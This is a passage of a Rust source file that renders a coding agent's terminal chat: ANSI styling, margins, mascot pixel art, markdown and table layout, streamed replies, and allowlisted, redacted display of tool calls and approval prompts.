//! How chat output looks: styles, the start screen, reply markdown, and the
//! display rules for tool activity and approval prompts. Pure functions only:
//! the chat loop in `terminal.rs` decides when to print.
use crate::agent::AgentEvent;
use crate::redact::redact;
use crate::tools::{ToolEvent, ToolOutcome};
use serde_json::json;
use std::io::{self, Write};

/// How chat output looks. `tty` (stdin, stdout and stderr are all terminals)
/// adds the spinner and per-turn token line; `color` (a tty without `NO_COLOR`)
/// adds ANSI styling. Both off is the plain, pipe-friendly output scripts use.
#[derive(Clone, Copy, Default)]
pub struct Style {
    pub verbose: bool,
    pub tty: bool,
    pub color: bool,
}

pub(crate) const ACCENT: &str = "\x1b[1;38;5;208m";
/// The user's `>` prompt on a terminal: blue, so it never reads as Pip's orange.
pub(crate) const USER: &str = "\x1b[1;38;5;75m";
/// A pending approval (#78): bold gold, used for nothing else, so a question
/// that waits on the user can't be taken for tool output.
pub(crate) const ASK: &str = "\x1b[1;38;5;220m";
/// A known `/command` in the input box (#81): the hue `/help` lists them in.
pub(crate) const COMMAND: &str = "\x1b[38;5;208m";
/// Back to the default text color, leaving other styling alone.
pub(crate) const PLAIN: &str = "\x1b[39m";
pub(crate) const DIM: &str = "\x1b[2m";
/// Normal weight again, keeping any color.
const UNDIM: &str = "\x1b[22m";
pub(crate) const RESET: &str = "\x1b[0m";
/// Keyword hues in the dim tool lines (#64), by meaning and from Pip's coat:
/// a tool's name (his orange), a success (tan), a failure (red, the one
/// off-palette hue, so it can't be missed) and "did not run or did not
/// finish" (his pink).
const TOOL: &str = "38;5;208";
const OK: &str = "38;5;180";
const BAD: &str = "38;5;196";
const WARN: &str = "38;5;211";
/// Back to column 0 and erase to the end of the screen: with the cursor on the
/// top row of the live region (spinner or prompt, then the status bar), this
/// removes the whole region so normal output can print in its place (#53).
pub(crate) const CLEAR_LIVE: &str = "\r\x1b[J";
/// Cursor to the top-left and erase the visible screen, leaving scrollback
/// alone (no `3J`), then one blank row of top margin: the start screen draws
/// from the top (#95).
pub const CLEAR_SCREEN: &str = "\x1b[H\x1b[2J\r\n";

/// Columns on each side of the chat on a terminal: with color, the outer one
/// is an orange bar, a background-colored space so copied text stays clean.
const MARGIN: usize = 2;
const BAR: &str = "\x1b[48;5;208m \x1b[49m";

/// The margins around the chat on a terminal: the left one after every `\r`
/// and `\n` written, the right bar before every `\n`, and a line longer than
/// `width()` continues on a new row, under the line's indent, inside the
/// margins. Every cursor move is relative or starts from `\r`, so the whole
/// screen shifts together. Off (`pad` false) it writes through unchanged.
/// ponytail: one char = one column; track display width if wide text shows.
pub struct Padded<W> {
    pub inner: W,
    pad: bool,
    color: bool,
    /// The column inside the margin, the row's leading spaces (still counting
    /// while `leading`) and how far into an escape sequence.
    column: usize,
    lead: usize,
    leading: bool,
    escape: Escape,
}

#[derive(Clone, Copy, Default)]
enum Escape {
    #[default]
    None,
    Started,
    /// A CSI sequence and its last number so far (`\x1b[12C`).
    Csi(usize),
}

impl<W> Padded<W> {
    pub fn new(inner: W, pad: bool, color: bool) -> Self {
        Self {
            inner,
            pad,
            color,
            column: 0,
            lead: 0,
            leading: true,
            escape: Escape::None,
        }
    }

    /// The margins, starting a row: with color both bars, so a row nothing
    /// ends (the blank one under the status bar) has its right bar too.
    fn margin(&mut self, out: &mut Vec<u8>) {
        match self.color {
            true => {
                self.end(out);
                out.extend(format!("\r{BAR}\x1b[{}G", MARGIN + 1).bytes());
            }
            false => out.extend([b' '; MARGIN]),
        }
        (self.column, self.lead, self.leading) = (0, 0, true);
    }

    /// The right bar, in the last column: ending a row, since erasing
    /// (`\x1b[K`, `\x1b[J`) may have taken it.
    fn end(&self, out: &mut Vec<u8>) {
        if self.color {
            out.extend(format!("\x1b[{}G{BAR}", width() + 2 * MARGIN).bytes());
        }
    }
}

impl<W: Write> Write for Padded<W> {
    fn write(&mut self, buf: &[u8]) -> io::Result<usize> {
        if !self.pad {
            return self.inner.write(buf);
        }
        let limit = width();
        let mut out = Vec::with_capacity(buf.len() + 16);
        for &byte in buf {
            match (self.escape, byte) {
                (Escape::None, b'\r' | b'\n') => {
                    if byte == b'\n' {
                        self.end(&mut out);
                    }
                    out.push(byte);
                    self.margin(&mut out);
                    continue;
                }
                (Escape::None, 0x1b) => self.escape = Escape::Started,
                (Escape::Started, b'[') => self.escape = Escape::Csi(0),
                (Escape::Started, _) => self.escape = Escape::None,
                (Escape::Csi(n), b'0'..=b'9') => {
                    self.escape = Escape::Csi(n.saturating_mul(10) + usize::from(byte - b'0'))
                }
                (Escape::Csi(_), b';') => self.escape = Escape::Csi(0),
                // Other parameters and intermediates (`?`, `>`) end nothing.
                (Escape::Csi(_), 0x20..=0x3f) => {}
                (Escape::Csi(n), _) => {
                    self.escape = Escape::None;
                    match byte {
                        b'C' => self.column += n.max(1),
                        b'D' => self.column = self.column.saturating_sub(n.max(1)),
                        _ => {}
                    }
                }
                // UTF-8 continuation bytes are part of the character before.
                (Escape::None, 0x80..=0xbf) => {}
                (Escape::None, _) => {
                    if self.column >= limit {
                        // Under the row's indent, if that leaves room.
                        let lead = self.lead.min(limit / 2);
                        self.end(&mut out);
                        out.push(b'\n');
                        self.margin(&mut out);
                        out.extend(" ".repeat(lead).bytes());
                        (self.column, self.leading) = (lead, false);
                    }
                    self.leading &= byte == b' ';
                    self.lead += usize::from(self.leading);
                    self.column += 1;
                }
            }
            out.push(byte);
        }
        self.inner.write_all(&out)?;
        Ok(buf.len())
    }

    fn flush(&mut self) -> io::Result<()> {
        self.inner.flush()
    }
}
pub(crate) const SPINNER: [char; 10] = ['⠋', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏'];

impl Style {
    /// Plain output unless every stream is a terminal: scripts and pipes stay clean.
    pub fn detect(verbose: bool) -> Self {
        use std::io::IsTerminal;
        let tty =
            io::stdin().is_terminal() && io::stdout().is_terminal() && io::stderr().is_terminal();
        let env = |name| std::env::var_os(name).filter(|value| !value.is_empty());
        Self {
            verbose,
            tty,
            color: tty
                && env("NO_COLOR").is_none()
                && env("TERM").is_none_or(|term| term != "dumb"),
        }
    }

    pub(crate) fn paint(&self, code: &'static str) -> &'static str {
        if self.color { code } else { "" }
    }

    /// A fixed label with a foreground hue, preserving the line's intensity.
    /// Never for untrusted text; without color it is the word unchanged.
    fn keyword(&self, hue: &str, word: &str) -> String {
        if self.color {
            format!("\x1b[{hue}m{word}\x1b[39m")
        } else {
            word.to_owned()
        }
    }
}

/// Pip, the orange tabby (#39), as half-block pixel art: two pixel rows per text
/// row. O orange, D dark stripe, K eyes and patch, P pink, W cream; anything else is empty.
const PIP: [&str; 18] = [
    "..................",
    ".O..........O.....",
    ".OO........OO.....",
    ".OPO.DKDD.OPO.....",
    ".OOOOKDDOOOOO.....",
    "OOKKKOOOOOOOOO....",
    "OKKKKKOOOKKKDO....",
    "OKKKKWPPWOOOOO....",
    "KOOOOWWWWOOOOD....",
    ".OOOOOWWOOOOO.....",
    "...OOOWWOOO.......",
    "..OODWWWWDOO......",
    "..OOWWWWWWOO....O.",
    ".ODOWWWWWWODO...OO",
    ".OOOWWWWWWOOO....O",
    ".ODOOWWWWOODO....O",
    ".OOOOOOOOOOOOOOOOO",
    "..WWO.OOOO.OWW....",
];

/// Without color the pixel art means nothing, so plain ASCII stands in.
const PIP_ASCII: [&str; 5] = [
    r"   /\_/\",
    r"  ( #.- )",
    r"   > ^ <",
    r"  /     \",
    r" (  | |  )~",
];

/// The start screen: Pip beside `info` lines, the first one bold. Shown once,
/// only on a terminal.
pub fn banner(color: bool, info: &[String]) -> String {
    let art: Vec<String> = if color {
        let pixel = |c: u8| match c {
            b'O' => Some(208),
            b'D' => Some(166),
            b'K' => Some(235),
            b'P' => Some(211),
            b'W' => Some(223),
            _ => None,
        };
        PIP.chunks(2)
            .map(|rows| {
                let mut line = String::new();
                for (top, bottom) in rows[0].bytes().zip(rows[1].bytes()) {
                    line += &match (pixel(top), pixel(bottom)) {
                        (None, None) => format!("{RESET} "),
                        (Some(t), None) => format!("{RESET}\x1b[38;5;{t}m▀"),
                        (None, Some(b)) => format!("{RESET}\x1b[38;5;{b}m▄"),
                        (Some(t), Some(b)) => format!("\x1b[38;5;{t};48;5;{b}m▀"),
                    };
                }
                line + RESET
            })
            .collect()
    } else {
        PIP_ASCII.iter().map(|line| format!("{line:<12}")).collect()
    };
    // Info starts a third of the way down, beside the face.
    let offset = art.len() / 3;
    let mut text = String::new();
    for (row, line) in art.iter().enumerate() {
        text += line;
        if let Some(i) = row.checked_sub(offset).filter(|i| *i < info.len()) {
            text += "   ";
            match i {
                0 if color => text += &format!("\x1b[1m{}{RESET}", info[0]),
                _ => text += &info[i],
            }
        }
        text += "\n";
    }
    text
}

/// `~/x` for paths under `$HOME`, otherwise the path as is.
pub fn short_path(path: &std::path::Path) -> String {
    let home = std::env::var_os("HOME").map(std::path::PathBuf::from);
    match home.as_ref().and_then(|home| path.strip_prefix(home).ok()) {
        Some(rest) => format!("~/{}", rest.display()),
        None => path.display().to_string(),
    }
}

/// The dim two-line status bar under the input box, spinner or approval
/// question (#53): `items` one per line, `hint` pushed right on the second when
/// it fits, each line cut to `width` so it never wraps.
/// ponytail: one char = one column; wide characters can still wrap it.
pub(crate) fn status_bar(style: Style, items: &[String; 2], hint: &str, width: usize) -> String {
    // Two columns of indent; the last column stays free so no terminal wraps.
    let room = width.saturating_sub(3);
    let line = |items: &str, hint: &str| {
        // Controls (even newlines) would break the fixed-height region.
        let items: String = items
            .chars()
            .map(|c| if c.is_control() { '\u{fffd}' } else { c })
            .collect();
        let used = items.chars().count() + hint.chars().count();
        let line: String = if !hint.is_empty() && used + 3 <= room {
            format!("{items}{}{hint}", " ".repeat(room - used))
        } else {
            items.chars().take(room).collect()
        };
        format!("{}  {line}{}", style.paint(DIM), style.paint(RESET))
    };
    format!("{}\n{}", line(&items[0], ""), line(&items[1], hint))
}

/// A dim full-width line, above and below the input box.
pub(crate) fn rule(style: Style, width: usize) -> String {
    format!(
        "{}{}{}",
        style.paint(DIM),
        "─".repeat(width),
        style.paint(RESET)
    )
}

/// The line that opens an approval prompt on a terminal (#78, #94): labelled,
/// so it stands out without color too, and short, so it never wraps. Only an
/// allowlisted tool name is echoed.
pub(crate) fn approval_heading(style: Style, action: &str) -> String {
    let name = action.split([' ', ':']).next().unwrap_or_default();
    let heading = match TOOLS.iter().any(|(tool, _)| *tool == name) {
        true => format!("Approval needed · {name}"),
        false => "Approval needed".into(),
    };
    format!("{}{heading}{}", style.paint(ASK), style.paint(RESET))
}

/// Draws a live region and leaves the cursor after `prompt`: `above` (empty,
/// or rows each ending in a newline), the prompt row, then `below`. The rows
/// below are reserved by printing them (scrolling if at the bottom), then the
/// cursor goes back up, so later redraws never scroll.
pub(crate) fn live_prompt(above: &str, prompt: &str, below: &str) -> String {
    let rows = below.matches('\n').count() + 1;
    format!("{CLEAR_LIVE}{above}\n{below}\x1b[{rows}A\r{prompt}")
}

/// Reply text, neutralized first; with color, markdown styling on top, laid
/// out for the reply gutter. Without color it is the text as written.
pub(crate) fn reply_text(style: Style, text: &str) -> String {
    let text = display_text(text);
    match style.color {
        true => markdown(&text, width().saturating_sub(2)),
        false => text,
    }
}

/// One reply message. On a terminal: a blank line, then Pip's orange `●` with
/// the text indented beside it (no label, no box: copied text stays clean).
/// Otherwise the plain `Assistant:` line scripts read.
pub(crate) fn reply_block(style: Style, text: &str) -> String {
    let text = reply_text(style, text);
    let bullet = format!("{}●{}", style.paint(ACCENT), style.paint(RESET));
    if !style.tty {
        let label = format!("{}Assistant:{}", style.paint(ACCENT), style.paint(RESET));
        return format!("{label} {text}\n");
    }
    let mut block = String::from("\n");
    let room = width().saturating_sub(2);
    let text: Vec<String> = text.split('\n').map(|line| wrap(line, room)).collect();
    for (index, line) in text.join("\n").split('\n').enumerate() {
        match (index, line.is_empty()) {
            (0, _) => block += &format!("{bullet} {line}"),
            (_, true) => {}
            _ => block += &format!("  {line}"),
        }
        block += "\n";
    }
    block
}

/// One reply line laid out in `width` columns: broken at spaces, later rows
/// hanging under the text after the line's indent and list or quote marker
/// (`• `, `│ `, `1. `). A word wider than a row stays whole; the margin writer
/// breaks it. Styling codes take no columns and stay where they were.
/// ponytail: a style open across a break (a link's underline) also covers
/// the hang's spaces; close and reopen it per row if that shows.
fn wrap(line: &str, width: usize) -> String {
    if visible_width(line) <= width {
        return line.to_owned();
    }
    let plain = visible(line);
    let rest = plain.trim_start_matches(' ');
    let marker = rest.split_once(' ').map_or("", |(marker, _)| marker);
    let numbered = marker.len() > 1
        && marker.ends_with('.')
        && marker[..marker.len() - 1]
            .bytes()
            .all(|b| b.is_ascii_digit());
    let marked = numbered || ["•", "◦", "▪", "│", "-", "*", "+"].contains(&marker);
    let hang = plain.len() - rest.len()
        + if marked {
            marker.chars().count() + 1
        } else {
            0
        };
    let hang = hang.min(width / 2);
    // The styled line splits where `hang` visible columns end.
    let (mut seen, mut escape, mut split) = (0, false, line.len());
    for (at, c) in line.char_indices() {
        if !escape && c != '\x1b' {
            if seen == hang {
                split = at;
                break;
            }
            seen += 1;
        }
        escape = (escape || c == '\x1b') && c != 'm';
    }
    let (mut out, mut column, mut fresh) = (line[..split].to_owned(), hang, true);
    // Spaces beyond a clamped hang go.
    for word in line[split..].trim_start_matches(' ').split(' ') {
        let size = visible_width(word);
        if !fresh && column + 1 + size > width {
            out += &format!("\n{}", " ".repeat(hang));
            (column, fresh) = (hang, true);
        }
        if !fresh {
            out.push(' ');
            column += 1;
        }
        out += word;
        column += size;
        fresh = false;
    }
    out
}

/// The text of a styled line, without its codes.
fn visible(text: &str) -> String {
    let mut escape = false;
    text.chars()
        .filter(|&c| {
            let hidden = escape || c == '\x1b';
            escape = hidden && c != 'm';
            !hidden
        })
        .collect()
}

/// One reply shown while it arrives (#62). Text is drawn a paragraph at a
/// time, each once the blank line after it arrives: a table or code fence is
/// then complete, so what is printed never has to be redrawn, and the pieces
/// add up to exactly `reply_block` of the whole text.
/// ponytail: re-renders the reply so far at each paragraph (O(n²) in reply
/// length); keep fence/table state between paragraphs if that ever shows.
#[derive(Default)]
pub(crate) struct ReplyStream {
    text: String,
    /// Bytes of `text` already drawn, and what they were drawn as.
    end: usize,
    shown: String,
}

impl ReplyStream {
    /// More text arrived: what to print now, often nothing.
    pub(crate) fn push(&mut self, style: Style, delta: &str) -> String {
        self.text += delta;
        match self.text.rfind("\n\n") {
            Some(end) if end > self.end => {
                self.end = end;
                self.draw(reply_block(style, &self.text[..end]))
            }
            _ => String::new(),
        }
    }

    /// The reply is complete as `text`: the part of its block not printed yet.
    pub(crate) fn finish(&mut self, style: Style, text: &str) -> String {
        let rest = self.draw(reply_block(style, text));
        *self = Self::default();
        rest
    }

    /// A block whose start disagrees with the screen (the terminal was
    /// resized mid-reply) is printed whole: repeated text, never lost text.
    fn draw(&mut self, block: String) -> String {
        let rest = block
            .strip_prefix(&*self.shown)
            .unwrap_or(&block)
            .to_owned();
        self.shown = block;
        rest
    }
}

/// `/help` output: with color, each line's leading `/command` in the tool hue.
pub(crate) fn help_text(style: Style, text: &str) -> String {
    let text = display_text(text);
    if !style.color {
        return text;
    }
    let lines = text.split('\n').map(|line| {
        let end = line.find(' ').unwrap_or(line.len());
        match line.starts_with('/') {
            true => format!("\x1b[{TOOL}m{}\x1b[39m{}", &line[..end], &line[end..]),
            false => line.to_owned(),
        }
    });
    lines.collect::<Vec<_>>().join("\n")
}

/// Terminal columns inside the side margins, read fresh for every draw so
/// resizes are picked up.
pub(crate) fn width() -> usize {
    rustix::termios::tcgetwinsize(io::stderr()).map_or(80, |size| {
        usize::from(size.ws_col).saturating_sub(2 * MARGIN).max(1)
    })
}

/// Terminal rows, read fresh like `width()`; 24 when unknown.
pub(crate) fn height() -> usize {
    rustix::termios::tcgetwinsize(io::stderr())
        .ok()
        .map(|size| usize::from(size.ws_row))
        .filter(|&rows| rows > 0)
        .unwrap_or(24)
}

/// Markdown as rows of at most `width` columns for the explorer (#97):
/// neutralized (tabs as spaces), styled with color, wrapped like a reply.
pub(crate) fn page_lines(color: bool, text: &str, width: usize) -> Vec<String> {
    let text = display_text(&text.replace('\t', "    "));
    let text = if color { markdown(&text, width) } else { text };
    text.split('\n')
        .flat_map(|line| {
            let wrapped = wrap(line, width);
            wrapped
                .split('\n')
                .flat_map(|row| chop(row, width))
                .collect::<Vec<_>>()
        })
        .collect()
}

/// A styled row cut into pieces of `width` visible columns: a word wider
/// than the row is split instead of overflowing.
/// ponytail: a style open across a cut does not carry to the next piece.
fn chop(row: &str, width: usize) -> Vec<String> {
    let (mut out, mut piece, mut seen, mut escape) = (Vec::new(), String::new(), 0, false);
    for c in row.chars() {
        let hidden = escape || c == '\x1b';
        escape = hidden && c != 'm';
        if !hidden {
            if seen == width.max(1) {
                out.push(std::mem::take(&mut piece));
                seen = 0;
            }
            seen += 1;
        }
        piece.push(c);
    }
    out.push(piece);
    out
}

const CODE: &str = "\x1b[38;5;180m";

/// The styled subset (#66), applied only with color; everything else is kept
/// as written. Block: `#` headings, `-`/`*`/`+` bullets (marker by depth),
/// `>` quotes, `---` rules, fenced code and GitHub tables. Inline: `**bold**`,
/// `` `code` `` and `[text](url)`. Input is already neutralized, so the only
/// escapes in the output are the fixed SGR codes added here.
/// ponytail: no `*`/`_` emphasis, numbered-list restyling, link titles or
/// URLs containing `)`; those stay raw, add when replies need them.
fn markdown(text: &str, width: usize) -> String {
    let lines: Vec<&str> = text.split('\n').collect();
    let (mut out, mut fenced, mut next) = (Vec::new(), false, 0);
    while let Some(&line) = lines.get(next) {
        next += 1;
        if line.trim_start().starts_with("```") {
            fenced = !fenced;
            out.push(format!("{DIM}{line}{RESET}"));
        } else if fenced {
            out.push(format!("{CODE}{line}{RESET}"));
        } else if let Some(&delimiter) = lines.get(next)
            && line.contains('|')
            && is_delimiter(delimiter)
            && cells(line).len() == cells(delimiter).len()
        {
            let rows = lines[next + 1..]
                .iter()
                .take_while(|row| row.contains('|'))
                .count();
            let body = &lines[next + 1..next + 1 + rows];
            out.push(table(line, delimiter, body, width));
            next += 1 + rows;
        } else {
            out.push(block_line(line, width));
        }
    }
    out.join("\n")
}

/// One line outside fences and tables.
fn block_line(line: &str, width: usize) -> String {
    let trimmed = line.trim_start();
    let indent = &line[..line.len() - trimmed.len()];
    if let Some(quoted) = trimmed.strip_prefix('>') {
        let quoted = quoted.strip_prefix(' ').unwrap_or(quoted);
        let inner = block_line(quoted, width.saturating_sub(2));
        return format!("{indent}{DIM}│{RESET} {inner}");
    }
    if let Some(title) = trimmed.strip_prefix('#') {
        return format!(
            "{ACCENT}{}{RESET}",
            title.trim_start_matches('#').trim_start()
        );
    }
    let rule = trimmed.trim_end();
    if rule.len() >= 3
        && ['-', '*', '_']
            .iter()
            .any(|m| rule.chars().all(|c| c == *m))
    {
        return format!("{DIM}{}{RESET}", "─".repeat(width.min(40)));
    }
    let item = ["- ", "* ", "+ "]
        .iter()
        .find_map(|marker| trimmed.strip_prefix(marker));
    match item {
        // Nested items keep their indent and get a quieter marker per level.
        Some(rest) => {
            let bullet = ['•', '◦', '▪'][(indent.len() / 2).min(2)];
            format!("{indent}{bullet} {}", inline(rest))
        }
        None => inline(line),
    }
}

/// `**bold**`, `` `code` `` and `[text](url)`; unmatched markers style to the
/// end of the line and never past it.
fn inline(text: &str) -> String {
    let (mut styled, mut bold, mut code) = (String::new(), false, false);
    let mut rest = text;
    while let Some(c) = rest.chars().next() {
        if !code && rest.starts_with("**") {
            bold = !bold;
            styled += if bold { "\x1b[1m" } else { "\x1b[22m" };
            rest = &rest[2..];
        } else if c == '`' {
            code = !code;
            styled += if code { CODE } else { "\x1b[39m" };
            rest = &rest[1..];
        } else if !code
            && c == '['
            && let Some((label, url, len)) = link(rest)
        {
            // The URL stays visible: the label alone could hide where it goes.
            styled += &match label == url {
                true => format!("\x1b[4m{url}\x1b[24m"),
                false => format!(
                    "\x1b[4m{}\x1b[24m \x1b[38;5;75m({url})\x1b[39m",
                    inline(label)
                ),
            };
            rest = &rest[len..];
        } else {
            styled.push(c);
            rest = &rest[c.len_utf8()..];
        }
    }
    if bold || code {
        styled += RESET;
    }
    styled
}

/// `[label](url)` at the start of `rest`: the label, the URL and the bytes used.
fn link(rest: &str) -> Option<(&str, &str, usize)> {
    let close = rest.find("](")?;
    let end = close + 2 + rest[close + 2..].find(')')?;
    let (label, url) = (&rest[1..close], &rest[close + 2..end]);
    let valid = !label.is_empty()
        && !label.contains('[')
        && !url.is_empty()
        && !url.contains(char::is_whitespace);
    valid.then_some((label, url, end + 1))
}

/// A table row's cells: outer pipes optional, `\|` is a literal pipe.
fn cells(row: &str) -> Vec<String> {
    let row = row.trim();
    let row = row.strip_prefix('|').unwrap_or(row);
    let row = match row.strip_suffix('|') {
        Some(inner) if !inner.ends_with('\\') => inner,
        _ => row,
    };
    let (mut cells, mut cell) = (Vec::new(), String::new());
    let mut chars = row.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\\' if chars.peek() == Some(&'|') => {
                chars.next();
                cell.push('|');
            }
            '|' => cells.push(std::mem::take(&mut cell)),
            c => cell.push(c),
        }
    }
    cells.push(cell);
    cells.iter().map(|cell| cell.trim().to_owned()).collect()
}

/// The `|---|:--:|` row that makes the line above it a table header.
fn is_delimiter(row: &str) -> bool {
    row.contains('|')
        && cells(row).iter().all(|cell| {
            let dashes = cell.trim_start_matches(':').trim_end_matches(':');
            !dashes.is_empty() && dashes.chars().all(|c| c == '-')
        })
}

/// Columns on screen: our SGR codes take none.
/// ponytail: one char = one column; wide characters misalign a table.
fn visible_width(text: &str) -> usize {
    visible(text).chars().count()
}

/// Aligned columns under a bold header (`--:` columns right-aligned). A table
/// wider than `width` becomes one `header: value` block per row instead, so
/// a narrow terminal never wraps a row into noise.
/// ponytail: no cell wrapping; add it if stacked rows read worse than a grid.
fn table(header: &str, delimiter: &str, rows: &[&str], width: usize) -> String {
    let indent = &header[..header.len() - header.trim_start().len()];
    let style = |row: &str| cells(row).iter().map(|cell| inline(cell)).collect();
    let head: Vec<String> = style(header);
    let right: Vec<bool> = cells(delimiter)
        .iter()
        .map(|cell| cell.ends_with(':') && !cell.starts_with(':'))
        .collect();
    let rows: Vec<Vec<String>> = rows
        .iter()
        .map(|row| {
            // Short rows are padded and extra cells dropped, as GitHub does.
            let mut row: Vec<String> = style(row);
            row.resize(head.len(), String::new());
            row
        })
        .collect();
    let bold = |cell: &String| format!("\x1b[1m{cell}\x1b[22m");
    let widths: Vec<usize> = (0..head.len())
        .map(|column| {
            let cells = rows.iter().map(|row| &row[column]).chain([&head[column]]);
            cells.map(|cell| visible_width(cell)).max().unwrap_or(0)
        })
        .collect();
    let total = indent.len() + widths.iter().sum::<usize>() + 2 * (head.len() - 1);
    if total > width && !rows.is_empty() {
        let record = |row: &Vec<String>| {
            let fields = row.iter().zip(&head);
            let lines = fields.map(|(cell, name)| format!("{indent}{}: {cell}", bold(name)));
            lines.collect::<Vec<_>>().join("\n")
        };
        return rows.iter().map(record).collect::<Vec<_>>().join("\n\n");
    }
    let line = |row: Vec<String>| {
        let padded = row.iter().enumerate().map(|(column, cell)| {
            let pad = " ".repeat(widths[column] - visible_width(cell));
            match right[column] {
                true => format!("{pad}{cell}"),
                false => format!("{cell}{pad}"),
            }
        });
        let line = padded.collect::<Vec<_>>().join("  ");
        format!("{indent}{}", line.trim_end())
    };
    let dashes = widths.iter().map(|width| "─".repeat(*width)).collect();
    let mut out = vec![
        line(head.iter().map(bold).collect()),
        format!("{DIM}{}{RESET}", line(dashes)),
    ];
    out.extend(rows.into_iter().map(line));
    out.join("\n")
}

/// The only tool names ever echoed, with their spinner labels. A name the
/// model invents is never shown. Adding a tool means adding it here.
/// Every tool `main.rs` can register; anything else shows as unrecognized.
const TOOLS: [(&str, &str); 11] = [
    ("goals", "planning"),
    ("delegate", "delegating"),
    ("skill", "loading a skill"),
    ("remember", "saving a note"),
    ("read_file", "running read_file"),
    ("list_files", "running list_files"),
    ("code_search", "running code_search"),
    ("bash", "running bash"),
    ("edit_file", "running edit_file"),
    ("web_search", "searching the web"),
    ("web_fetch", "fetching a web page"),
];

pub(crate) fn running_label(name: &str) -> &'static str {
    TOOLS
        .iter()
        .find(|(tool, _)| *tool == name)
        .map_or("running a tool", |(_, label)| label)
}

/// The most characters of one tool input shown on its `tool:` line.
const INPUT_LIMIT: usize = 300;

/// A display allowlist, not a transcript. Each known tool shows its listed
/// inputs with likely credentials redacted (#70, best effort); unknown tools'
/// inputs, result values, error messages and interruption reasons can contain
/// private content and stay hidden.
/// `verbose` is the explicit opt-in that lifts the allowlist: it adds raw tool
/// inputs and outcomes (JSON, one line each) and request/response metadata.
pub(crate) fn display_event(
    event: AgentEvent<'_>,
    style: Style,
    output: &mut impl Write,
    errors: &mut impl Write,
) -> io::Result<()> {
    if style.verbose {
        // JSON keeps each record on one line; display_text neutralizes controls.
        let line = match &event {
            AgentEvent::AssistantText(_)
            | AgentEvent::TextDelta(_)
            | AgentEvent::UnseenDelta(_) => None,
            AgentEvent::Request(items) => Some(format!("api request ({items} history items)")),
            AgentEvent::Steered(_) => None,
            AgentEvent::Retry {
                attempt,
                wait,
                error,
            } => Some(format!(
                "api retry {attempt}/{} in {}s: {error}",
                crate::api::RETRIES,
                wait.as_secs()
            )),
            AgentEvent::Response(reply) => Some(format!(
                "api response (status={}, input_tokens={}, output_tokens={}, items={})",
                reply.status,
                reply.usage.input_tokens,
                reply.usage.output_tokens,
                reply.output.len()
            )),
            AgentEvent::Tool(ToolEvent::Requested(call)) => Some(format!(
                "tool input {}",
                json!({"name": call.name, "call_id": call.call_id, "arguments": call.arguments})
            )),
            AgentEvent::Tool(ToolEvent::Finished(call, outcome)) => Some(format!(
                "tool output {}",
                json!({"call_id": call.call_id, "outcome": outcome})
            )),
            AgentEvent::Crew(..)
            | AgentEvent::Task(_)
            | AgentEvent::Stopped(_)
            | AgentEvent::Transcript(_)
            | AgentEvent::Compacted { .. } => None,
        };
        if let Some(line) = line {
            let dim = match &event {
                AgentEvent::Tool(ToolEvent::Requested(_)) => true,
                AgentEvent::Tool(ToolEvent::Finished(_, outcome)) => !matches!(
                    outcome,
                    ToolOutcome::Failed { .. } | ToolOutcome::Error { .. }
                ),
                _ => false,
            };
            writeln!(
                errors,
                "{}verbose: {}{}",
                if dim { style.paint(DIM) } else { "" },
                display_text(&line),
                if dim { style.paint(RESET) } else { "" }
            )?;
        }
    }
    match event {
        // The terminal draws deltas itself, through a `ReplyStream`.
        AgentEvent::Request(_)
        | AgentEvent::Retry { .. }
        | AgentEvent::Response(_)
        | AgentEvent::TextDelta(_)
        | AgentEvent::UnseenDelta(_)
        | AgentEvent::Task(_)
        | AgentEvent::Stopped(_)
        | AgentEvent::Transcript(_) => Ok(()),
        // Of what a crew member does (#76), only its tool lines show, nested
        // under the delegation and named: `socks: read_file path="…"`, then
        // `socks: result: ok`, since crew members running at once (#116)
        // interleave their lines.
        AgentEvent::Crew(name, inner) => {
            let (from, to) = match inner {
                AgentEvent::Tool(ToolEvent::Requested(_)) => ("tool: ", format!("{name}: ")),
                AgentEvent::Tool(ToolEvent::Finished(..)) => {
                    ("result: ", format!("{name}: result: "))
                }
                _ => return Ok(()),
            };
            let mut lines = Vec::new();
            display_event(*inner, style, &mut io::sink(), &mut lines)?;
            let text = String::from_utf8_lossy(&lines).replacen(from, &to, 1);
            // A result's reset comes after its newline: not a line of its own.
            let reset = style.paint(RESET);
            for line in text.lines().filter(|line| *line != reset) {
                let indent = if style.tty { "  " } else { "" };
                writeln!(errors, "{indent}{line}{reset}")?;
            }
            errors.flush()
        }
        AgentEvent::AssistantText(text) => {
            write!(output, "{}", reply_block(style, text))?;
            output.flush()
        }
        // A steering message (#146), as it joins the turn.
        AgentEvent::Steered(text) => {
            let indent = if style.tty { "  " } else { "" };
            writeln!(
                errors,
                "{indent}{}steering: {}{}",
                style.paint(USER),
                display_text(&text.replace(char::is_control, " ")),
                style.paint(RESET)
            )?;
            errors.flush()
        }
        AgentEvent::Compacted { reason, .. } => {
            writeln!(
                errors,
                "compacted ({reason}): a summary replaces the earlier history"
            )?;
            errors.flush()
        }
        AgentEvent::Tool(ToolEvent::Requested(call)) => {
            write!(errors, "{}", style.paint(DIM))?;
            // On a terminal, tool lines hang under the turn they belong to.
            if style.tty {
                write!(errors, "  ⎿ ")?;
            }
            let (name, hue) = TOOLS
                .iter()
                .find(|(tool, _)| *tool == call.name)
                .map_or(("[unrecognized tool]", WARN), |(tool, _)| (*tool, TOOL));
            write!(errors, "tool: {}", style.keyword(hue, name))?;
            // The inputs worth showing, in order. edit_file's texts are in its
            // approval prompt; an unrecognized tool's inputs stay hidden.
            let keys: &[&str] = match call.name.as_str() {
                "read_file" => &["path", "start_line", "max_lines"],
                "list_files" | "edit_file" => &["path"],
                "web_fetch" => &["url"],
                "code_search" => &["pattern", "path", "file_type", "case_sensitive"],
                "bash" => &["command"],
                "web_search" => &["query"],
                "remember" => &["scope"],
                "delegate" => &["agent", "goal", "question"],
                "goals" => &["goals"],
                _ => &[],
            };
            let input = serde_json::from_str::<serde_json::Value>(&call.arguments).ok();
            let mut shown = false;
            for (index, key) in keys.iter().enumerate() {
                // The goals list (#123) reads as one line of text.
                let goals = crate::goals::parse(&call.arguments)
                    .filter(|_| *key == "goals")
                    .map(|goals| crate::goals::text(&goals, "; ").into());
                let value = input.as_ref().and_then(|input| input.get(key));
                match goals.as_ref().or(value) {
                    Some(serde_json::Value::String(value)) => {
                        // Likely credentials are hidden (#70), long values cut.
                        // JSON quoting keeps even newline/tab values on one line.
                        let mut value = display_text(&redact(value));
                        if let Some((cut, _)) = value.char_indices().nth(INPUT_LIMIT) {
